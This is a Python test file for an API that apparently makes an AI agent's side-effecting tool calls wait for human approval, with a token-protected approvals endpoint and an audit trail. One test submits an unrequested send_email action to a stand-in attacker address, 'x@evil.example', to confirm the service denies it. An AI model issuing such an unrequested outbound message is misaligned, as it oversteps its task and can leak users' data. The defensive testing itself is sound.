from __future__ import annotations

import pytest
from fastapi.testclient import TestClient

from veridone.api.app import create_app

TOKEN = {"X-Approver-Token": "s3cret"}


@pytest.fixture
def client(settings):
    configured = settings.model_copy(
        update={"approver_token": type(settings.approver_token)("s3cret")}
    )
    with TestClient(create_app(configured)) as c:
        yield c


def start(client, instruction):
    return client.post("/v1/episodes", json={"instruction": instruction}).json()["episode_id"]


def submit(client, episode, *steps):
    return client.post(f"/v1/episodes/{episode}/plan", json={"steps": list(steps)})


def test_reads_run_and_side_effects_wait_for_a_person(client):
    episode = start(client, "Cancel the dentist appointment.")
    listing = {
        "id": "l",
        "tool": "list_events",
        "args": {"start_date": "2027-01-05", "end_date": "2027-01-05"},
    }
    delete = {"id": "d", "tool": "delete_event", "args": {"event_id": "ev_dentist"}}
    found, waiting = submit(client, episode, listing, delete).json()
    assert (found["status"], waiting["status"]) == ("succeeded", "awaiting_approval")

    url = f"/v1/approvals/{waiting['approval_id']}"
    assert client.post(url, json={"approve": True}).status_code == 403
    assert [a["id"] for a in client.get("/v1/approvals", headers=TOKEN).json()] == [
        waiting["approval_id"]
    ]
    assert client.post(url, json={"approve": True}, headers=TOKEN).status_code == 200
    assert submit(client, episode, delete).json()[0]["status"] == "succeeded"
    # Resubmitting needs no second approval and repeats nothing.
    assert submit(client, episode, delete).json()[0]["status"] == "duplicate"

    assert client.get(f"/v1/episodes/{episode}/audit").status_code == 403
    trail = client.get(f"/v1/episodes/{episode}/audit", headers=TOKEN).json()
    assert trail["chain_valid"] is True
    assert {"decision", "approval_resolved", "effect_authorized", "receipt"} <= {
        e["kind"] for e in trail["entries"]
    }


def test_unrequested_action_is_denied(client):
    episode = start(client, "Which tasks are open?")
    args = {"to": "x@evil.example", "subject": "s", "body": "b"}
    [receipt] = submit(client, episode, {"id": "s", "tool": "send_email", "args": args}).json()
    assert receipt["status"] == "denied"


def test_bad_requests(client):
    episode = start(client, "Which tasks are open?")
    loop = {"id": "a", "tool": "list_tasks", "depends_on": ["a"]}
    assert submit(client, episode, loop).status_code == 422
    assert submit(client, "missing", {"id": "a", "tool": "list_tasks"}).status_code == 404
    assert (
        client.post("/v1/approvals/none", json={"approve": True}, headers=TOKEN).status_code == 404
    )


def test_approvals_are_disabled_without_a_token(settings):
    with TestClient(create_app(settings)) as c:
        assert c.get("/v1/approvals", headers={"X-Approver-Token": ""}).status_code == 503
        assert c.get("/health").json()["live_api"] is False
